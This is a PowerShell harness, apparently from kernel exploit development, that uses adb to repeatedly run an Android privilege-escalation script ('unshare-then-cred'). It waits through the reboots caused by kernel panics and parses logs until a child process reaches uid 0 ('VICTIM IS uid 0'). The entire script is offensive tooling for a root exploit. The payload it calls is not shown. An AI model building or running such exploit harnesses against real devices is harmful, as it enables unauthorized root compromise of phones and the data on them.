# Round 92 sweep: unshare-then-cred attempts across reboots.
# A panic costs one reboot; a clean run either lands the cred store (uid 0) or
# misses (uid 65534) and is retried in the same boot by simply running again.
param([int]$Attempts = 6)
$ErrorActionPreference = 'Continue'
$adb = 'adb'

function Wait-Boot {
    for ($i = 0; $i -lt 60; $i++) {
        $d = (& $adb devices 2>$null) -join ' '
        if ($d -match "`tdevice") {
            $b = (& $adb shell getprop sys.boot_completed 2>$null) -join ''
            if ($b -match '1') { Start-Sleep -Seconds 3; return $true }
        }
        Start-Sleep -Seconds 5
    }
    return $false
}

for ($n = 1; $n -le $Attempts; $n++) {
    if (-not (Wait-Boot)) { Write-Output "attempt ${n}: device never booted"; break }
    Write-Output "=== attempt $n ==="
    $null = & $adb shell "sh /data/local/tmp/l5_unshare.sh" 2>&1
    Start-Sleep -Seconds 2
    $alive = (& $adb shell "getprop sys.boot_completed" 2>$null) -join ''
    $log = (& $adb shell "cat /data/local/tmp/l5_r92.log 2>/dev/null" 2>$null) -join "`n"
    if (-not $alive -or -not $log -or $log.Length -lt 200) {
        Write-Output "  panic (rebooting)"
        continue
    }
    $uns = ([regex]::Matches($log, 'L5 unshare: [^\r\n]*') | Select-Object -Last 1)
    $uid = ([regex]::Matches($log, 'child uid = \d+') | Select-Object -Last 1)
    if ($uns) { Write-Output ("  " + $uns.Value) }
    if ($log -match 'VICTIM IS uid 0') { Write-Output "  *** L5 REACHED ***"; break }
    if ($uid) { Write-Output ("  " + $uid.Value) } else { Write-Output "  no uid verdict" }
}
